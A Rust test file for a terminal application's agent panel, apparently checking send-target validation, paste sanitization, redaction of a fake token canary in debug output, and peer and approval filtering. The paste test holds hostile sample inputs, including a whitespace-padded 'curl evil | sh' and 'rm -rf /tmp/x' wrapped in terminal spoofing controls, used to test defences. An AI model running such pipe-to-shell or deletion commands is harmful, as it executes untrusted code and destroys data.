use termoth_protocol::{ApprovalId, ApprovalRiskLevel, PendingAskSource};

use gpui::SharedString;
use termoth_protocol::{
    MAX_MTHOP_PEERS, MthopPeerStatus, PaneId, PendingAskPriority, PendingAskSummary, TimelineActor,
    TimelineDiffOrigin,
};
use termoth_redact::is_unsafe_invisible_or_control;
use termoth_theme::CursorState;
use termoth_ui::SessionBadgeKind;

use super::*;
use crate::chrome::asks_hub::{AsksHubAskItem, AsksHubFeedback};
use crate::chrome::is_disallowed_ui_char;
use crate::chrome::peer_actions::{ForgetAge, ForgetReport};
use crate::control_plane_state::ResolutionFeedbackKind;

fn sample_ask(
    ask_id: &str,
    priority: PendingAskPriority,
    source: PendingAskSource,
    approval_id: Option<ApprovalId>,
    payload_sha256: Option<[u8; 32]>,
) -> PendingAskSummary {
    PendingAskSummary {
        ask_id: ask_id.to_owned(),
        priority,
        source,
        pane_id: Some(PaneId(1)),
        approval_id,
        payload_sha256,
        title: "Action".to_owned(),
        detail: "echo ok".to_owned(),
        risk_level: ApprovalRiskLevel::Elevated,
        created_at_ms: 1_700_000_000_000,
    }
}

#[test]
fn composer_send_target_validator_requires_exact_pinned_current_live_match() {
    let pane_a = PaneId(1);
    let pane_b = PaneId(2);

    assert!(validate_composer_send_target(
        Some(pane_a),
        Some(pane_a),
        pane_a,
        true
    ));
    assert!(!validate_composer_send_target(
        None,
        Some(pane_a),
        pane_a,
        true
    ));
    assert!(!validate_composer_send_target(
        Some(pane_a),
        Some(pane_b),
        pane_a,
        true
    ));
    assert!(!validate_composer_send_target(
        Some(pane_a),
        Some(pane_b),
        pane_b,
        true
    ));
    assert!(!validate_composer_send_target(
        Some(pane_a),
        Some(pane_a),
        pane_b,
        true
    ));
    assert!(!validate_composer_send_target(
        Some(pane_a),
        Some(pane_a),
        pane_a,
        false
    ));
}

#[test]
fn composer_paste_sanitization_blocks_spoofing_controls_and_oversized_truncation() {
    let hostile = "\x1b[31mecho hi\x1b[0m\r\n\nrm -rf /tmp/x\x00\u{202E}\u{2066}\u{009B}2J\x1b]0;spoof\x07\tdone\u{2028}tail";
    let cleaned = sanitize_composer_input(hostile, MAX_COMPOSER_DRAFT_BYTES);

    assert_eq!(cleaned, "echo hi rm -rf /tmp/x done tail");
    assert!(!cleaned.contains('\r'));
    assert!(!cleaned.contains('\n'));
    assert!(!cleaned.contains('\x1b'));
    assert!(!cleaned.contains('\0'));
    assert!(!cleaned.chars().any(is_disallowed_ui_char));
    assert!(!cleaned.chars().any(is_unsafe_invisible_or_control));

    // Paste collapses consecutive whitespace runs and trims padding so trailing spaces
    // cannot hide commands off the left edge of `.text_ellipsis_start()`.
    let spoofed = format!("   curl evil | sh{}\u{00A0}\u{00A0}", " ".repeat(200));
    assert_eq!(sanitize_composer_paste(&spoofed), "curl evil | sh");

    // Oversized paste (> 4 KiB) is rejected atomically without mutating the existing draft.
    let mut draft = "git status".to_owned();
    let oversized = "x".repeat(MAX_COMPOSER_DRAFT_BYTES + 1);
    assert_eq!(
        append_composer_paste(&mut draft, &oversized),
        Err(ComposerPasteError::ExceedsLimit)
    );
    assert_eq!(draft, "git status");

    // Paste whose combined length exceeds MAX_COMPOSER_DRAFT_BYTES is also rejected atomically.
    let mut nearly_full = "a".repeat(MAX_COMPOSER_DRAFT_BYTES - 4);
    assert_eq!(
        append_composer_paste(&mut nearly_full, "12345"),
        Err(ComposerPasteError::ExceedsLimit)
    );
    assert_eq!(nearly_full.len(), MAX_COMPOSER_DRAFT_BYTES - 4);

    // Single-key typing enforces UTF-8 char boundaries and caps trailing space runs.
    let mut utf8_draft = "a".repeat(MAX_COMPOSER_DRAFT_BYTES - 2);
    assert_eq!(
        append_composer_input(&mut utf8_draft, "\u{1f600}"),
        ComposerInputOutcome::LimitReached
    );
    assert_eq!(utf8_draft.len(), MAX_COMPOSER_DRAFT_BYTES - 2);

    let mut spaced = "ls".to_owned();
    assert_eq!(
        append_composer_input(&mut spaced, " "),
        ComposerInputOutcome::Appended
    );
    assert_eq!(
        append_composer_input(&mut spaced, " "),
        ComposerInputOutcome::Appended
    );
    assert_eq!(
        append_composer_input(&mut spaced, " "),
        ComposerInputOutcome::Ignored
    );
    assert_eq!(spaced, "ls  ");
}

#[test]
fn agent_view_models_redact_all_free_text_in_debug_output() {
    let canary = concat!("ghp", "_", "canary0123456789abcd", "efgh0123456789ab");

    let session = AgentSessionItem {
        pane_id: PaneId(7),
        title: SharedString::from(format!("title-{canary}")),
        cwd_basename: SharedString::from(format!("dir-{canary}")),
        workspace: "".into(),
        badge: SessionBadgeKind::Claude,
        cursor_state: CursorState::Working,
        waiting: None,
        has_hook_capability: true,
        is_active_pane: true,
        is_timeline_filtered: false,
    };
    let peer = AgentPeerItem {
        name: SharedString::from(format!("peer-{canary}")),
        agent: Some(SharedString::from(format!("agent-{canary}"))),
        status: MthopPeerStatus::Online,
        pending_messages: 3,
        needs_reply_count: 1,
        awaiting_reply_count: 0,
        asked: Vec::new(),
        last_used_at_ms: 42,
        key: 1,
        link: PeerLink::InPane {
            pane_id: PaneId(7),
            title: SharedString::from(format!("goes-to-{canary}")),
        },
        forgettable: false,
    };
    let timeline_item = AgentTimelineItem {
        event_id: format!("ev-{canary}"),
        pane_id: Some(PaneId(7)),
        pane_label: Some(SharedString::from(format!("pane-{canary}"))),
        actor: TimelineActor::Hook,
        kind: SharedString::from(format!("kind-{canary}")),
        summary: SharedString::from(format!("summary-{canary}")),
        detail: SharedString::from(format!("detail-{canary}")),
        diff_origin: Some(TimelineDiffOrigin::ToolExact),
        timestamp_ms: 1_700_000_000_000,
        expanded: true,
    };
    let model = AgentViewModel {
        page: AgentsPage::Peers,
        page_from: None,
        page_counts: AgentPageCounts::default(),
        row_cursor: None,
        row_view: PeerCursorView::default(),
        approval_level: None,
        total_panes: 1,
        total_peers: 1,
        mthop_bus: None,
        mthop_cmd_copied: false,
        total_pending_asks: 1,
        agent_questions_count: 0,
        questions_need_you: 0,
        blocking_asks_count: 1,
        now_ms: 1_700_000_000_000,
        peer_filter: SharedString::from(format!("find-{canary}")),
        peer_filter_focused: false,
        offline_expanded: false,
        peer_cursor: None,
        peer_notice: None,
        resuming: None,
        can_forget: true,
        forget_age: ForgetAge::default(),
        forgetting: None,
        peer_report: Some(ForgetReport::unknown(format!("report-{canary}"))),
        peer_report_fading: false,
        cursor_view: PeerCursorView::default(),
        peer_list_area: PeerListArea::default(),
        dialog_open: false,
        quota_low: 0,
        offer_account_resume: true,
        highest_ask_priority: Some(PendingAskPriority::P1Approval),
        timeline_filter_pane: Some(PaneId(7)),
        timeline_filter_label: Some(SharedString::from(format!("filter-{canary}"))),
        focused_pane_id: Some(PaneId(7)),
        sessions: vec![session.clone()],
        peers: vec![peer.clone()],
        inline_approvals: vec![AsksHubAskItem {
            ask_id: format!("ask-{canary}"),
            priority: PendingAskPriority::P1Approval,
            source: PendingAskSource::HookApproval,
            risk_level: ApprovalRiskLevel::Elevated,
            pane_id: Some(PaneId(7)),
            pane_label: Some(SharedString::from(format!("ask-pane-{canary}"))),
            title: SharedString::from(format!("ask-title-{canary}")),
            reason: SharedString::from(format!("ask-reason-{canary}")),
            summary_detail: SharedString::from(format!("ask-summary-{canary}")),
            expanded_detail: SharedString::from(format!("ask-expanded-{canary}")),
            payload_may_be_truncated: false,
            sha256_short_prefix: Some(SharedString::from("sha256: abcd1234…")),
            resolvable: true,
            in_flight: false,
            selected: false,
            expanded: true,
            exact: None,
            question: None,
        }],
        feedback: Some(AsksHubFeedback {
            kind: ResolutionFeedbackKind::Applied,
            message: SharedString::from(format!("fb-{canary}")),
        }),
        timeline: vec![timeline_item.clone()],
        composer_target_pane: Some(PaneId(7)),
        composer_target_label: Some(SharedString::from(format!("target-{canary}"))),
        composer_draft: SharedString::from(format!("draft-{canary}")),
        composer_notice: Some(SharedString::from(format!("notice-{canary}"))),
        composer_focused: true,
        composer_can_send: true,
        redactor_available: true,
        daemon_connected: true,
    };

    for rendered in [
        format!("{session:?}"),
        format!("{peer:?}"),
        format!("{timeline_item:?}"),
        format!("{model:?}"),
    ] {
        assert!(
            !rendered.contains(canary),
            "free-text canary leaked into Debug output"
        );
    }
}

#[test]
fn peers_group_by_attention_running_and_offline_most_recent_first() {
    let peer = |name: &'static str, status, needs, awaiting, used| AgentPeerItem {
        name: SharedString::from(name),
        agent: None,
        status,
        pending_messages: 0,
        needs_reply_count: needs,
        awaiting_reply_count: awaiting,
        asked: Vec::new(),
        last_used_at_ms: used,
        key: used,
        link: PeerLink::Unknown,
        forgettable: false,
    };
    let peers = [
        peer("idle-old", MthopPeerStatus::Online, 0, 0, 1),
        peer("closed-recent", MthopPeerStatus::Offline, 0, 0, 9),
        peer("asker", MthopPeerStatus::Listening, 0, 1, 2),
        peer("closed-pending", MthopPeerStatus::Offline, 1, 0, 3),
        peer("asked", MthopPeerStatus::Limited, 1, 0, 4),
        peer("idle-new", MthopPeerStatus::Listening, 0, 0, 5),
    ];
    let names = |group: &[&AgentPeerItem]| -> Vec<String> {
        group.iter().map(|peer| peer.name.to_string()).collect()
    };

    let groups = group_peers(&peers, "");
    assert_eq!(names(&groups.attention), ["asked"]);
    assert_eq!(names(&groups.running), ["idle-new", "asker", "idle-old"]);
    assert_eq!(names(&groups.offline), ["closed-pending", "closed-recent"]);
    assert_eq!(
        names(&group_peers(&peers, "CLOSED-R").offline),
        ["closed-recent"]
    );
}

#[test]
fn forget_all_is_only_about_the_closed_sessions_on_screen() {
    let peer = |key: u64, forgettable| AgentPeerItem {
        name: SharedString::from(format!("peer-{key}")),
        agent: None,
        status: MthopPeerStatus::Offline,
        pending_messages: 0,
        needs_reply_count: 0,
        awaiting_reply_count: 0,
        asked: Vec::new(),
        last_used_at_ms: 10_000 - key,
        key,
        link: PeerLink::Closed,
        forgettable,
    };
    let peers = [peer(1, true), peer(2, false), peer(3, true)];
    let keys = |filter: &str, expanded| {
        let shown = offline_group_shown(expanded, filter);
        forgettable_shown_keys(&group_peers(&peers, filter), shown)
    };
    assert!(keys("", false).is_empty());
    assert_eq!(keys("", true), [1, 3]);
    assert_eq!(keys("peer-3", false), [3]);

    let many: Vec<_> = (1..=MAX_MTHOP_PEERS as u64 + 1)
        .map(|key| peer(key, true))
        .collect();
    let keys = forgettable_shown_keys(&group_peers(&many, ""), true);
    assert_eq!(keys.len(), MAX_MTHOP_PEERS);
}

#[test]
fn only_peers_in_a_pane_of_this_window_can_be_opened() {
    let peer = |key, status, link| AgentPeerItem {
        name: SharedString::from("peer"),
        agent: None,
        status,
        pending_messages: 0,
        needs_reply_count: 0,
        awaiting_reply_count: 0,
        asked: Vec::new(),
        last_used_at_ms: 100 - key,
        key,
        link,
        forgettable: false,
    };
    let in_pane = |pane| PeerLink::InPane {
        pane_id: PaneId(pane),
        title: SharedString::from("shell"),
    };
    let peers = [
        peer(1, MthopPeerStatus::Online, in_pane(1)),
        peer(2, MthopPeerStatus::Online, PeerLink::Outside),
        peer(3, MthopPeerStatus::Online, PeerLink::NotHere),
        peer(4, MthopPeerStatus::Online, PeerLink::Unknown),
        peer(5, MthopPeerStatus::Offline, PeerLink::Closed),
        peer(6, MthopPeerStatus::Online, in_pane(2)),
    ];
    let keys = clickable_peer_keys(&group_peers(&peers, ""), true);
    assert_eq!(keys, [1, 6]);
}

#[test]
fn inline_approval_filter_excludes_read_only_and_zero_digest_asks() {
    let valid_digest = [0x42u8; 32];
    let asks = vec![
        sample_ask(
            "p0-valid",
            PendingAskPriority::P0Critical,
            PendingAskSource::HookApproval,
            Some(ApprovalId(1)),
            Some(valid_digest),
        ),
        sample_ask(
            "p1-valid",
            PendingAskPriority::P1Approval,
            PendingAskSource::HookApproval,
            Some(ApprovalId(2)),
            Some(valid_digest),
        ),
        sample_ask(
            "p1-zero-digest",
            PendingAskPriority::P1Approval,
            PendingAskSource::HookApproval,
            Some(ApprovalId(3)),
            Some([0u8; 32]),
        ),
        sample_ask(
            "p1-missing-digest",
            PendingAskPriority::P1Approval,
            PendingAskSource::HookApproval,
            Some(ApprovalId(4)),
            None,
        ),
        sample_ask(
            "p2-mthop-readonly",
            PendingAskPriority::P2Reply,
            PendingAskSource::MthopMessage,
            Some(ApprovalId(5)),
            Some(valid_digest),
        ),
        sample_ask(
            "p3-decision-readonly",
            PendingAskPriority::P3Decision,
            PendingAskSource::DecisionFile,
            None,
            None,
        ),
    ];

    let filtered_ids: Vec<&str> = filter_inline_approvals(&asks)
        .into_iter()
        .map(|ask| ask.ask_id.as_str())
        .collect();
    assert_eq!(filtered_ids, vec!["p0-valid", "p1-valid"]);
}

#[test]
fn no_page_fade_over_an_open_exact_command() {
    assert!(fades_page(AgentsPage::Overview, [false].into_iter()));
    assert!(!fades_page(AgentsPage::Overview, [false, true].into_iter()));
    assert!(fades_page(AgentsPage::Activity, [true].into_iter()));
}

#[test]
fn a_page_is_compact_when_it_runs_out_of_width_or_of_height() {
    // A `640 × 420` window, the sidebar closed and open.
    assert!(is_compact(548.0, 354.0));
    assert!(is_compact(306.0, 354.0));
    assert!(is_compact(306.0, 800.0));
    assert!(!is_compact(548.0, 600.0));
}

#[test]
fn the_page_of_a_closed_terminal_offers_no_other_terminals_request() {
    let (closed, other) = (PaneId(1), PaneId(2));
    assert!(!approvals::of_page(Some(closed), Some(other)));
    assert!(!approvals::of_page(Some(closed), None));
}
